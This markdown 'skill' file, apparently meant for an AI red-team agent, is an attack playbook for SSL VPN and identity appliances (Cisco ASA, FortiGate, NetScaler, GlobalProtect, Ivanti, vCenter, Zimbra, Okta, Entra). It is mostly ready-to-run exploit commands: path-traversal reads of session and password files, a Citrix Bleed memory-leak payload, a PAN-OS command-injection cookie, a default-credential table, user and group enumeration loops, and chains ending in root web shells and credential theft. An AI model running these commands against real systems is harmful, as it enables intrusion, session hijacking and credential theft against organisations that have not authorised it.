---
name: enterprise-appliance-attack
description: "External SSL VPN / remote-access appliance attack matrix — Cisco ASA/AnyConnect, Fortinet FortiGate/FortiOS, Citrix NetScaler/ADC, Palo Alto GlobalProtect, Pulse Secure / Ivanti Connect Secure, SonicWall, F5 Big-IP. Covers version fingerprinting, CVE matrix (2018-2026), AAA backend identification, default credentials, configuration-disclosure paths, pre-auth RCE/SSRF/path-traversal exploits where applicable. Built from authorized-engagement Cisco ASA testing plus 2024-2026 enterprise VPN CVE landscape. Use whenever the target's perimeter exposes any SSL VPN appliance or remote-access gateway — these are the most common initial-access points in 2024-2026 actor TTPs."
capability_id: enterprise-appliance-attack
doc_id: enterprise-appliance-attack
category: infra
vuln_class: rce
impact_tier: 0
decision: adopt
canonical: bughunter/enterprise-vpn-attack
sources:
  - bughunter/enterprise-vpn-attack
  - bughunter/hunt-sharepoint
  - bughunter/vmware-vcenter-attack
  - bughunter/m365-entra-attack
  - bughunter/okta-attack
tags: [rce, command-injection, ssrf, sqli, xss, ssti, lfi, path-traversal, auth-bypass, open-redirect, info-disclosure]
---
## When to use this skill

Trigger when recon surfaces:
- `*.<client>.example/+CSCOE+/logon.html` or similar `+CSCOE+` paths → Cisco ASA / AnyConnect
- `intranet.*` / `vpn.*` / `connect.*` / `webvpn.*` / `wc.*` / `remote.*` subdomains
- Port 443 returning login pages with `Server: Apache` or banner like "AnyConnect", "FortiGate", "NetScaler", "GlobalProtect", "Pulse", "Ivanti"
- TCP 8443 / 4443 / 10443 / 8888 (common VPN web-mgmt ports)
- HTTP responses with `Set-Cookie: webvpn=` (Cisco) / `SVPNCOOKIE=` (Fortinet) / `NSC_AAA=` (Citrix) / `DSAuthSession=` (Pulse) / `BIGipServer*` (F5)

DO NOT use for:
- Internal lateral-movement post-foothold (out of scope per user's boundary)
- VPN client-side bugs (different attack class)
- IPsec / L2TP / OpenVPN (different protocols, not SSL VPN web stack)

---

## Vendor identification (fingerprinting)

### Cisco ASA / AnyConnect
```bash
curl -skI 'https://target/+CSCOE+/logon.html' | head -10
# Look for: Set-Cookie: webvpn=; X-Frame-Options: SAMEORIGIN; CSP: ... block-all-mixed-content
# Login page contains: "AnyConnect", "CSCOE", "logon.html"
```
ASA version: not banner-disclosed in modern builds; need to derive from JS file paths or test specific paths.

```bash
# Path-based version hints (older builds leaked builds in URLs)
curl -sk 'https://target/+CSCOE+/sdesktop/scan-finalize?path=test'
curl -sk 'https://target/+CSCOE+/saml/sp/metadata'         # 200 = SAML auth enabled
curl -sk 'https://target/CSCOSSLC/config-auth'             # AnyConnect handshake endpoint
```

### Fortinet FortiGate / FortiOS
```bash
curl -skI 'https://target/remote/login' | head -10
# Look for: Set-Cookie: SVPNCOOKIE=, Server header missing or "xxxxxxxx-xxxxx"
# Login page contains: "FortiGate", "Fortinet", "SSL-VPN"
```
Version: `/remote/info` sometimes leaks (older), or `/login?username=` 302 response

### Citrix NetScaler / ADC / Gateway
```bash
curl -skI 'https://target/' | head -10
# Look for: Set-Cookie: NSC_AAA=, Set-Cookie: NSC_USER=, Server: NetScaler
# Login page contains: "NetScaler", "Citrix Gateway"

# Version banner
curl -sk 'https://target/vpn/index.html' | grep -oE 'NetScaler/[0-9.]+|NS[0-9.]+'
curl -sk 'https://target/menu/neo'                # 200 if vulnerable to CVE-2019-19781 era
```

### Palo Alto GlobalProtect
```bash
curl -skI 'https://target/global-protect/login.esp' | head -10
# Look for: Set-Cookie: PHPSESSID= (yes, GP uses PHP), Server: Apache (PA-VM internal)
# Page contains: "GlobalProtect Portal", "PAN-OS"

# Version banner via login page
curl -sk 'https://target/global-protect/login.esp' | grep -oE 'GlobalProtect Portal[\s\S]{0,200}'
# Or check meta tag
curl -sk 'https://target/global-protect/login.esp' | grep -oE 'panui-[0-9.]+'
```

### Pulse Secure / Ivanti Connect Secure
```bash
curl -skI 'https://target/dana-na/auth/url_default/welcome.cgi' | head -10
# Look for: Set-Cookie: DSAuthSession=, DSPREAUTH=
# Page contains: "Pulse Secure" or "Ivanti Connect Secure"

# Version
curl -sk 'https://target/dana-na/auth/url_default/welcome.cgi' | grep -oE 'Pulse Connect Secure[^<]*|ivanti[^<]*[0-9.]+'
```

### SonicWall NetExtender / SMA
```bash
curl -skI 'https://target/cgi-bin/welcome' | head -10
# Look for: Set-Cookie: swap=, swapauth=
# Page contains: "SonicWall", "NetExtender", "SMA"
```

### F5 Big-IP / APM
```bash
curl -skI 'https://target/my.policy' | head -10
# Look for: Set-Cookie: BIGipServer*, MRHSession=
# Server: BIG-IP (sometimes)
```

---

## CVE matrix — pre-auth or auth-bypass (2018-2026)

### Cisco ASA / AnyConnect

| CVE | Affects | Type | Test |
|---|---|---|---|
| **CVE-2018-0296** | ASA pre-9.x specific builds | Path traversal — info disclosure (sessions, config) | `GET /+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua` |
| **CVE-2020-3452** | ASA, FTD before specific patch levels | Path traversal — file read | `GET /+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest+/+CSCOT+/lua/test.lua` and variations |
| **CVE-2023-20269** | ASA, FTD specific | Auth bypass on SSL VPN | Brute-force a group + valid creds combo against `/+webvpn+/index.html` |
| **CVE-2024-20481** | RAVPN | DoS via crafted handshake | **SKIP in red team — disruptive** |

```bash
# Cisco CVE-2020-3452 — file read
curl -sk 'https://target/+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest+/+CSCOT+/lua/test.lua' | head -5

# Cisco CVE-2018-0296 — path traversal
curl -sk 'https://target/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua' | head -20

# Files commonly retrievable on vulnerable ASA:
# /+CSCOE+/portal_inc.lua    (portal inclusions — may reveal local users)
# /+CSCOE+/session_password.html
# /+CSCOE+/files/files.html
```

### Fortinet FortiGate / FortiOS

| CVE | Affects | Type | Test |
|---|---|---|---|
| **CVE-2018-13379** | FortiOS 5.4-6.0 | Path traversal — sslvpn_websession file read | `GET /remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession` |
| **CVE-2022-42475** | FortiOS 7.x specific | Heap overflow — pre-auth RCE | Complex exploit; test with `nuclei` template `CVE-2022-42475` |
| **CVE-2023-27997** (XORtigate) | FortiOS various | Heap overflow — pre-auth RCE | Public PoCs exist; nuclei template available |
| **CVE-2024-21762** | FortiOS 6.x-7.x | OOB write — pre-auth RCE | Public PoC; nuclei template `CVE-2024-21762` |
| **CVE-2024-55591** | FortiOS 7.0-7.4 | Auth bypass on FortiOS Node.js websocket admin interface | `GET /endpoint` on admin-interface port |

```bash
# Fortinet CVE-2018-13379 — most reliably-fingerprintable file read
curl -sk --path-as-is 'https://target/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'
# Response contains plaintext usernames + sessions if vulnerable

# Fortinet credential dump format (from CVE-2018-13379 dumps that hit pastebin in 2021):
# IP:PORT     username     password     (and others)
```

### Citrix NetScaler / ADC / Gateway

| CVE | Affects | Type | Test |
|---|---|---|---|
| **CVE-2019-19781** (Shitrix) | ADC/Gateway 10.5-13.0 specific | Path traversal → RCE via XML upload | `GET /vpn/../vpns/cfg/smb.conf` |
| **CVE-2022-27518** | ADC/Gateway with SAML configured | Pre-auth RCE | Complex; test with nuclei |
| **CVE-2023-3519** | NetScaler ADC/Gateway 13.0-13.1 specific | Pre-auth RCE via crafted HTTP | Public PoCs exist |
| **CVE-2023-4966** (Citrix Bleed) | NetScaler ADC/Gateway 13.0-14.1 | Memory disclosure → session token theft | `POST /oauth/idp/.well-known/openid-configuration` with crafted Host header — long Host header triggers memory leak in response |

```bash
# Citrix Bleed (CVE-2023-4966) detection
HOST=$(python3 -c "print('A' * 24812)")
curl -sk -X POST -H "Host: $HOST" "https://target/oauth/idp/.well-known/openid-configuration" -o response.txt
# If response is large (>10KB) and contains random memory contents — vulnerable
# Session tokens often present in the memory dump

# CVE-2019-19781 file read
curl -sk --path-as-is 'https://target/vpn/../vpns/cfg/smb.conf'
```

### Palo Alto GlobalProtect

| CVE | Affects | Type | Test |
|---|---|---|---|
| **CVE-2024-3400** | PAN-OS 10.2-11.1 with GP enabled | Command injection — pre-auth RCE | `POST /ssl-vpn/login.esp` with crafted Cookie header containing `SESSID=../../../var/log/pan/test.txt` |

```bash
# CVE-2024-3400 detection
curl -sk -X POST 'https://target/ssl-vpn/login.esp' \
  -H 'Cookie: SESSID=../../../var/log/pan/test_$(id)_test.txt' \
  --data 'jsessionid=test'
# Look for file-creation side-effect on test path — palo creates file with command output
```

### Pulse Secure / Ivanti Connect Secure / Policy Secure

| CVE | Affects | Type | Test |
|---|---|---|---|
| **CVE-2019-11510** | Pulse Connect Secure 8.x-9.x | Arbitrary file read | `GET /dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/` |
| **CVE-2021-22893** | Pulse Connect Secure 9.x | Pre-auth RCE | Complex multi-step; test with nuclei |
| **CVE-2024-21887** | Ivanti Connect Secure 9.1-22.6 | Command injection on web component | `POST /api/v1/totp/user-backup-code/` with crafted body |
| **CVE-2023-46805** | Ivanti Connect Secure 9.1-22.6 | Auth bypass | Combined with 21887 for full chain |

```bash
# CVE-2019-11510 — Pulse file read
curl -sk --path-as-is 'https://target/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/'
```

### SonicWall

| CVE | Affects | Type | Test |
|---|---|---|---|
| **CVE-2021-20016** | SMA 100 series specific firmware | SQL injection — pre-auth | nuclei template available |
| **CVE-2024-40766** | SonicOS specific | Access-control flaw | Specific firmware versions |

---

## SAML SP / IdP misconfigurations (always check)

Most enterprise VPNs now use SAML for SSO. Check SP metadata:

```bash
# Cisco ASA
curl -sk 'https://target/+CSCOE+/saml/sp/metadata' | head -50

# Fortinet
curl -sk 'https://target/remote/saml/metadata' | head -50

# Citrix
curl -sk 'https://target/saml/login' | head -30
```

Look for:
- `AuthnRequestsSigned="false"` → see `hunt-saml` for XSW exploitation
- `WantAssertionsSigned="false"` → severe; assertion-replay possible
- Audience-restriction validation gaps
- Public SP signing cert (for replay/forging attacks)

---

## Default credentials (test sparingly — lockout risk)

| Vendor | User | Password | Notes |
|---|---|---|---|
| Cisco ASA | admin | cisco | Default factory; rarely seen in prod |
| Cisco ASA | enable_15 | cisco | Console |
| Fortinet | admin | (empty) | Factory default |
| Citrix NetScaler | nsroot | nsroot | Factory default |
| Citrix NetScaler | nsroot | (serial number) | Newer firmware |
| Palo Alto | admin | admin | Factory default |
| Pulse Secure | admin | password | Factory; CIS-hardened changes this |
| F5 Big-IP | root | default | Factory |
| F5 Big-IP | admin | admin | Common alternate |
| SonicWall | admin | password | Factory |

⚠ Most enterprise targets have changed these. Test ≤2 attempts per account to avoid lockout.

---

## Group / tunnel-group enumeration (Cisco-specific)

Cisco ASA AAA groups can sometimes be enumerated without auth.

```bash
# Tunnel group enumeration via timing
for group in DefaultRAGroup DefaultWEBVPNGroup SSLVPN Employees Contractors Vendors Partners Sales Marketing IT; do
  ms=$(curl -sk --max-time 10 -o /dev/null -w "%{time_total}" \
    -X POST "https://target/+webvpn+/index.html" \
    -d "username=test&password=test&group_list=$group&tgroup=&Login=Login")
  echo "$group: ${ms}s"
done
# Larger differential timing = group exists; valid groups respond slower in some builds
```

---

## AAA backend identification

After auth fails, look at error response details:

| Pattern in response | AAA backend |
|---|---|
| `a0=2` (Cisco) | Unknown user |
| `a0=3` (Cisco) | Wrong password |
| `a0=4` (Cisco) | Login restricted |
| `a0=12` (Cisco) | Account locked |
| `a0=115` (Cisco) | Generic auth fail (LDAP/RADIUS/AD layer error) |
| AADSTS in response body | Backed by Entra (SAML) |
| `Authentication failed via RADIUS` | RADIUS backend |
| `Invalid username or password` (generic) | LDAP or local DB |

If you see SAML/Entra in the flow, pivot to `m365-entra-attack` skill for cred-spray strategy.

---

## Common probe sequence (5-minute fingerprint)

```bash
TARGET="vpn.target.com"

# Cisco
curl -skI "https://$TARGET/+CSCOE+/logon.html" 2>&1 | head -3
curl -sk "https://$TARGET/+CSCOE+/saml/sp/metadata" -o /tmp/cisco_saml.xml; ls -la /tmp/cisco_saml.xml
curl -sk --path-as-is "https://$TARGET/+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest" -o /tmp/cisco_cve.html

# Fortinet
curl -skI "https://$TARGET/remote/login" 2>&1 | head -3
curl -sk --path-as-is "https://$TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" -o /tmp/forti_cve.txt; head -c 200 /tmp/forti_cve.txt

# Citrix
curl -skI "https://$TARGET/" 2>&1 | head -3
curl -sk --path-as-is "https://$TARGET/vpn/../vpns/cfg/smb.conf" -o /tmp/citrix_cve.txt; head -c 200 /tmp/citrix_cve.txt
HOST=$(python3 -c "print('A' * 24812)")
curl -sk -X POST -H "Host: $HOST" "https://$TARGET/oauth/idp/.well-known/openid-configuration" -o /tmp/citrix_bleed.txt
wc -c /tmp/citrix_bleed.txt

# Palo Alto
curl -skI "https://$TARGET/global-protect/login.esp" 2>&1 | head -3

# Pulse / Ivanti
curl -skI "https://$TARGET/dana-na/auth/url_default/welcome.cgi" 2>&1 | head -3
curl -sk --path-as-is "https://$TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/" -o /tmp/pulse_cve.txt; head -c 200 /tmp/pulse_cve.txt
```

---

## Nuclei templates for fast triage

Nuclei has high-quality templates for most of the above CVEs. Single command sweeps:

```bash
nuclei -u https://target/ \
  -tags vpn,cisco-asa,fortinet,citrix,palo-alto,pulse-secure,sonicwall,f5 \
  -severity high,critical -rl 5
```

Add `-as` (auto-scan) for broader vuln coverage but slower.

---

## Operational discipline

- **Banner-stripped servers (no version disclosure)** are good defense-in-depth — record as positive finding even if no CVE found
- **Rate-limit yourself** — these appliances often log every request to a SIEM. Patient pace, jittered timing.
- **SAML metadata is anonymous** — pull it. It's intel about AAA backend.
- **Don't run pre-auth-RCE PoCs in red team without explicit OK** — accidentally bricking a VPN concentrator = catastrophic for the client. Detection-only tests first, then escalate with permission.
- **Document the AAA backend identification** — knowing whether ASA uses RADIUS-to-local vs SAML-to-Entra changes downstream attack paths.

---

## Bridge to neighboring skills

- `m365-entra-attack` — when AAA backend is Entra SAML; cred-spray strategy carries over
- `hunt-saml` — XSW / signature-stripping if SAML SP is misconfigured
- `mid-engagement-ir-detection` — appliances generate noisy logs; watch for IPS rules being deployed mid-engagement
- `redteam-mindset` — banner-stripped ≠ "not vulnerable"; keep digging via behavioral fingerprints

---

## Anti-patterns

- **Don't conclude "patched" from a 404 on one CVE path** — patches deploy unevenly; test 3+ CVEs per vendor
- **Don't trust the version banner alone** — appliance vendors often backport fixes without bumping the version string
- **Don't run heavy nuclei scans without rate-limiting** — these appliances are critical infrastructure
- **Don't fingerprint by trying all CVE PoCs immediately** — start with non-disruptive HEAD + version-banner probes
- **Don't skip SAML metadata** — even when the appliance is patched, SAML SP misconfig is its own attack surface

---

## Related Skills & Chains

- **`hunt-rce`** — Every major VPN appliance (Pulse Secure, Fortinet, Citrix, Ivanti, Palo Alto) has shipped pre-auth path-traversal-to-RCE in the last 24 months. Chain primitive: VPN appliance CVE (e.g., Ivanti ICS CVE-2024-21887, Citrix Bleed CVE-2023-4966, Fortinet CVE-2024-21762) → `hunt-rce` pre-auth path traversal → arbitrary file write into web-root → request the file → web-shell as `root` → VPN config + LDAP bind credentials extracted.
- **`hunt-saml`** — VPN SAML SP misconfig persists even on fully-patched appliances. Chain primitive: appliance patched against latest CVE but `/saml/metadata` reachable → IdP fingerprinted → `hunt-saml` XSW or comment-injection against IdP → forged assertion → VPN session established without password/MFA.
- **`vmware-vcenter-attack`** — Post-VPN-foothold the natural next pivot is vCenter. Chain primitive: VPN web-shell → cred extraction from VPN appliance config (LDAP bind, RADIUS shared secret) → reuse against internal vCenter → if scope permits, `vmware-vcenter-attack` → datacenter takeover.
- **`hunt-ntlm-info`** — Some VPN appliances expose anonymous NTLM on management paths. Chain primitive: VPN admin portal NTLM Type-2 capture → `hunt-ntlm-info` AV_PAIR decode → internal AD forest name → `m365-entra-attack` Entra spray on synced tenant.
- **`mid-engagement-ir-detection`** + **`redteam-report-template`** — VPN appliance CVE exploitation is high-noise; SOC patches fast. Chain primitive: confirmed CVE → baseline capture via `mid-engagement-ir-detection` → if appliance updates mid-test, capture the patched-state as a SECOND finding → run both findings through `triage-validation` → package via `redteam-report-template` with explicit critical-infrastructure framing.

---

## Field techniques (bb context)

> Sources: recon-skills (MIT) — vmware-vcenter-attack, exchange-owa-attack, zimbra-attack, okta-attack, m365-entra-attack.

### VMware vCenter / Workspace ONE / Aria

**Fingerprint (external-only):**
```bash
# TLS cert CN often contains "vcenter" or "vcs"
echo | openssl s_client -connect TARGET:443 2>/dev/null | openssl x509 -noout -subject 2>/dev/null

# UI redirect and SAML metadata — confirms vCenter
curl -skI "https://TARGET/ui/" | grep -i "location\|server"
curl -sk "https://TARGET/websso/SAML2/Metadata" | grep -i "entityID\|vsphere"

# REST API version (unauthenticated on some builds)
curl -sk "https://TARGET/rest/appliance/system/version"

# Aria / vRealize Network Insight banner
curl -skI "https://TARGET/saml/authn" | grep -i "location\|server"
```

**CVE matrix (external-exploitable):**

| CVE | Component | Type | Scope-safe detection probe |
|---|---|---|---|
| **CVE-2021-21972** | vCenter vROps plugin ≤ 7.0 U1c | Pre-auth arbitrary file upload → RCE | `GET /ui/vropspluginui/rest/services/uploadova` — 200/405 = plugin present, 404 = absent or patched |
| **CVE-2021-21985** | vCenter vSAN Health Check ≤ 7.0 U2b | Pre-auth RCE via vSAN plugin | `GET /ui/h5-vsan/rest/proxy/service/com.vmware.vsan.client.services.capability.VsanCapabilityProvider/getCapabilities` — probe for 200 vs 404 |
| **CVE-2021-22005** | vCenter Analytics service ≤ 6.7 U3o/7.0 U2d | Pre-auth file upload → RCE | `GET /analytics/telemetry/ph/api/hyper/send?_c&_i=test` — 200 = endpoint live, signals vulnerability window |
| **CVE-2022-22954** | Workspace ONE Access / Identity Manager ≤ 21.08 | FreeMarker SSTI → pre-auth RCE | `GET /catalog-portal/ui/oauth/verify?error=&deviceUdid=test` — 200 with reflection = probe surface exists |
| **CVE-2022-22972** | Workspace ONE Access / vRA | Host-header auth bypass | Send crafted `Host:` header to `/vcac/#/login` — compare response with and without; 302 redirect to admin = bypass |
| **CVE-2023-20887** | Aria Operations for Networks ≤ 6.10 | Pre-auth command injection | `GET /saml/authn` → 302 = endpoint live; if build ≤ 6.10, treat as critical candidate; use nuclei `cve-2023-20887.yaml` for safe detection |
| **CVE-2023-34048** | vCenter DCERPC (TCP 2012) | OOB write → pre-auth RCE (APT zero-day) | Port scan only — `nc -zv TARGET 2012`; if open AND vCenter ≤ 8.0 U2, escalate. No safe PoC probe exists; flag for manual review |
| **CVE-2024-37085** | ESXi Active Directory integration | AD "ESX Admins" group bypass (ransomware-favorite) | Detection only: check whether ESXi management port (TCP 443/902) is internet-facing; if it is and target uses AD join, note the bypass vector (requires AD write access — out of scope for external BB unless AD is in scope) |

**Non-destructive enumeration:**
```bash
# Managed Object Browser — frequently left enabled, leaks VM names and configs
curl -sk "https://TARGET/mob/" | grep -i "vmware\|vCenter\|datacenter"

# vSphere REST API — unauthenticated host listing on some builds
curl -sk "https://TARGET/rest/vcenter/host" | python3 -m json.tool 2>/dev/null | head -20

# Workspace ONE / Identity Manager SSO paths
curl -skI "https://TARGET/SAAS/auth/login"
curl -skI "https://TARGET/hc/en/catalogs"

# Aria / vRealize automation
curl -skI "https://TARGET/vco/api/info"   # version leak
curl -skI "https://TARGET/vcac/#/login"
```

**Nuclei templates:** `vmware-vcenter-*.yaml`, `cve-2021-21972.yaml`, `cve-2022-22954.yaml`, `cve-2023-20887.yaml`

**Anti-pattern:** CVE-2023-34048 has no safe external PoC; never attempt DCERPC exploitation — document port exposure only.

---

### Exchange / OWA

**Fingerprint:**
```bash
# Header-based detection
curl -skI "https://TARGET/owa/" | grep -iE "x-owa-version|x-feserver|x-backendcookie|x-powered-by-plesk"

# Version from auth page source
curl -sk "https://TARGET/owa/auth/logon.aspx" | grep -oE '(Exchange|15\.[0-9]+\.[0-9]+)'

# Autodiscover for hybrid Office 365 detection
curl -sk "https://TARGET/autodiscover/autodiscover.xml" | grep -i "Protocol\|Type\|ASUrl"
```

**NTLM Type-2 challenge → AD info leak (no credentials needed):**
```bash
# Send NTLM Type-1 Negotiate; server returns Type-2 challenge encoding domain/forest/computer name
curl -skI "https://TARGET/owa/" \
  -H "Authorization: Negotiate TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==" \
  | grep -i "www-authenticate"

# Decode the base64 Negotiate blob returned; AV_PAIRS contain:
#   MsvAvNbComputerName (type 1) — NETBIOS computer name
#   MsvAvNbDomainName  (type 2) — NETBIOS domain (internal AD domain)
#   MsvAvDnsComputerName (type 3) — FQDN of Exchange server
#   MsvAvDnsDomainName   (type 4) — AD domain (e.g. corp.example.com)
#   MsvAvDnsTreeName     (type 5) — AD forest root
# This is unauthenticated information disclosure — reportable if internal domain leaks externally

# EWS endpoint (also responds to NTLM probe)
curl -skI "https://TARGET/EWS/Exchange.asmx" \
  -H "Authorization: Negotiate TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==" \
  | grep -i "www-authenticate"
```

**Password spray surface assessment (caution — lockout risk; assess only, do not spray without explicit scope):**
```bash
# Identify the spray endpoint and auth mechanism
curl -skI "https://TARGET/owa/auth/owaauth.dll"      # OWA form-post auth
curl -skI "https://TARGET/owa/auth.owa"               # newer builds
# Check for: BasicAuth vs. FormsAuth vs. NTLM vs. ADFS redirect
# If forms-auth → lockout is Exchange policy (default 5-10 attempts); check before any spray
```

**ADFS / Office 365 hybrid detection:**
```bash
# If OWA redirects to sts.example.com or login.microsoftonline.com → federated
curl -skIL "https://TARGET/owa/" | grep -i "location"
# federation endpoint reveals IdP type; pivot to m365-entra-attack or hunt-saml
```

---

### Zimbra

**Fingerprint:**
```bash
# Header / title detection
curl -skI "https://TARGET/" | grep -i "zimbra\|zmail"
curl -sk "https://TARGET/" | grep -oP '<title>[^<]+' | head -3

# Version from unauthenticated SOAP endpoint
curl -sk -X POST "https://TARGET/service/soap/" \
  -H "Content-Type: application/xml" \
  -d '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Header><context xmlns="urn:zimbra"/></soap:Header><soap:Body><GetVersionInfoRequest xmlns="urn:zimbraAdmin"/></soap:Body></soap:Envelope>' \
  | grep -oE '<VersionString>[^<]+|<ReleaseString>[^<]+'

# Download page — sometimes leaks version
curl -sk "https://TARGET/zimbra/downloads/index.html" | grep -oE 'Zimbra[^<]+'
```

**SOAP user enumeration (detection-only — single probe per user, no spray):**
```bash
# Different SOAP fault codes for missing vs. present users
curl -sk -X POST "https://TARGET/service/soap/" \
  -H "Content-Type: application/xml" \
  -d '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><AuthRequest xmlns="urn:zimbraAccount"><account by="name">test@TARGET</account><password>INVALID_SENTINEL_ONLY</password></AuthRequest></soap:Body></soap:Envelope>' \
  | grep -oE 'Code>[^<]+|Text>[^<]+'
# deliberately wrong — never a real credential; fault-code differential only
# NoSuchAccountFault = user does not exist
# authentication failed = user EXISTS (different error code)
```

**CVE matrix:**

| CVE | Affected | Type | Detection probe |
|---|---|---|---|
| **CVE-2022-37042** | < 8.8.15 P34 / < 9.0.0 P27 | Auth bypass via UploadServlet path traversal → RCE | `curl -sk "https://TARGET/service/upload?fmt=raw&query=&to=test" -X POST -d "test"` — 200 with upload ID = endpoint live and likely vulnerable; confirm version |
| **CVE-2023-37580** | < 8.8.15 P41 | Reflected XSS in login page | `curl -sk "https://TARGET/public/login.jsp?loginOp=logout&client=preferred&reason=test"` — check if `reason` param reflects in response |
| **CVE-2022-27925** | < 8.8.15 P33 | Admin console mboximport RCE (requires admin creds — post-auth) | Detect admin console at `https://TARGET:7071/zimbraAdmin/`; note if TCP 7071 is internet-exposed |

**Internal SSRF via service proxy (if Zimbra is in scope):**
```bash
# /service/proxy passes the target URL server-side — probe for SSRF
curl -sk "https://TARGET/service/proxy?target=http://169.254.169.254/latest/meta-data/" | head -5
# 200 with AWS metadata = confirmed SSRF; treat as critical
```

---

### Okta

**Tenant discovery:**
```bash
# Standard naming patterns
EP="TARGET_ORG"   # e.g. acme, acme-corp, acme-us
for SUFFIX in "" "-admin" "-preview"; do
  STATUS=$(curl -skI "https://${EP}${SUFFIX}.okta.com/api/v1/meta/schemas/user/default" \
    -o /dev/null -w "%{http_code}")
  echo "${EP}${SUFFIX}.okta.com → $STATUS"
done

# EMEA region
curl -skI "https://${EP}.okta-emea.com/.well-known/okta-organization"

# Tenant confirmation
curl -sk "https://${EP}.okta.com/.well-known/okta-organization" | python3 -m json.tool 2>/dev/null | grep -E '"id"|"subdomain"'

# DNS: look for CNAME to oktapreview.com or okta.com
for PREFIX in sso login auth okta id; do
  dig +short "${PREFIX}.TARGET_DOMAIN" CNAME | grep -i okta
done
```

**Authentication flow analysis (always before any spray):**
```bash
# Determine: SAML vs OIDC vs password, MFA factors, lockout policy
curl -sk "https://TENANT.okta.com/.well-known/openid-configuration" | python3 -m json.tool | grep -E '"issuer"|"authorization_endpoint"'

# Check SAML metadata for apps
curl -sk "https://TENANT.okta.com/app/APP_ID/sso/saml/metadata"
```

**User enumeration — timing/error differential (single probe per account; stop immediately if lockout signals):**
```bash
# Method: /api/v1/authn returns different errors for missing vs. existing users
curl -sk -X POST "https://TENANT.okta.com/api/v1/authn" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json" \
  -d '{"username":"nonexistent_xyzzy@example.com","password":"Sentinel1!"}' \
  | python3 -m json.tool | grep -E '"errorCode"|"status"'
# E0000095 / AUTHENTICATION_FAILED = user exists; E0000095 with "There is no account with the Username" = absent
# Note: Okta hardened this in 2024; differential is tenant-config-dependent — verify on a known-valid address first
```

**OIDC redirect_uri tampering:**
```bash
# Enumerate OIDC apps and test redirect_uri whitelist enforcement
curl -sk "https://TENANT.okta.com/oauth2/v1/authorize?response_type=token&client_id=CLIENT_ID&redirect_uri=https://attacker.example&scope=openid&nonce=test" -D - | grep -i "location\|error"
# Open redirect or token leak = reportable misconfig
```

**CVE probes:**

| CVE | Type | Detection |
|---|---|---|
| **CVE-2024-0981** | AD/LDAP DelAuth bcrypt cache-key auth bypass | If Okta uses AD/LDAP delegation (`/api/v1/authn` returns `LOCKED_OUT` then succeeds on retry with a DIFFERENT password): flag for manual validation — exploitable when bcrypt cache key mismatches |
| **CVE-2024-10327** | Okta Verify iOS push-response bypass | Detection only: confirm whether target Okta org enforces Okta Verify as sole MFA factor; if yes, note susceptibility; no external probe possible |

**Push-notification fatigue check (informational — do not spam):**
```bash
# Can the org receive push MFA? Check factor enrollment endpoints (requires valid session)
curl -sk "https://TENANT.okta.com/api/v1/authn/factors" -H "Accept: application/json" | grep -i "push\|OKTA_VERIFY"
# If push is enrolled with no number-challenge: note push-fatigue susceptibility as informational
```

---

### Microsoft 365 / Entra ID

**Tenant discovery and type detection:**
```bash
# NameSpaceType: Managed = Entra-native; Federated = external IdP (ADFS/Okta/Ping)
DOMAIN="example.com"
curl -sk "https://login.microsoftonline.com/getuserrealm.srf?login=probe@${DOMAIN}&xml=1" \
  | grep -oE '<NameSpaceType>[^<]+|<AuthURL>[^<]+|<FederationBrandName>[^<]+'

# Tenant ID from openid-configuration
curl -sk "https://login.microsoftonline.com/${DOMAIN}/.well-known/openid-configuration" \
  | python3 -m json.tool | grep '"issuer"'

# Tenant validity check — 404 = tenant doesn't exist, 200 = valid
curl -skI "https://login.microsoftonline.com/${DOMAIN}/v2.0/.well-known/openid-configuration" | head -2
```

**User enumeration — vectors with 2026 hardening status:**
```bash
# Config-dependent — verify differential on a known-valid address before relying on it (Microsoft has hardened some tenants)
curl -sk -X POST "https://login.microsoftonline.com/common/GetCredentialType" \
  -H "Content-Type: application/json" \
  -d '{"Username":"test@example.com","isOtherIdpSupported":true}' \
  | python3 -m json.tool | grep -E '"IfExistsResult"|"ThrottleStatus"'
# IfExistsResult: 0 = user exists, 1 = no account, 4 = throttled, 5 = exists (other IdP), 6 = exists (federated)

# ✅ Federated tenant ADFS endpoint — user existence visible via ADFS error
# If AuthURL returned above points to on-prem ADFS, probe that endpoint directly
```

**AADSTS error code reference (memorize for spray interpretation):**
| Code | Meaning | Action |
|---|---|---|
| AADSTS50034 | Account does not exist | User absent — skip |
| AADSTS50126 | Invalid password, account exists | Valid user, wrong password |
| AADSTS50053 | Account locked out | Smart Lockout triggered — stop immediately |
| AADSTS50076 | MFA required | Valid user + valid password, but MFA blocks access |
| AADSTS50158 | External challenge (device compliance, etc.) | Valid user + valid password, CA blocks |
| AADSTS50128 | Tenant does not exist | Wrong tenant name |
| AADSTS700016 | App not found | Wrong client_id |

**Smart Lockout discipline (10-attempt default threshold):**
- Entra default: 10 failed attempts → temporary lockout (~60 s); counter resets on correct password
- Never exceed 3 attempts per account per hour in bug-bounty context
- Use AADSTS50053 as a hard stop signal — immediately cease that account

**ROPC credential validation (detection / authorized engagement only):**
```bash
# Resource Owner Password Credentials — bypasses browser-based CA in many configs
# Use ONE probe with a known-bad sentinel to confirm endpoint is live:
curl -sk -X POST "https://login.microsoftonline.com/TENANT_ID/oauth2/v2.0/token" \
  -d "grant_type=password&client_id=1b730954-1685-4b74-9bfd-dac224a7b894&scope=openid&username=probe@example.com&password=SENTINEL_INVALID_ONLY" \
  | python3 -m json.tool | grep '"error"'
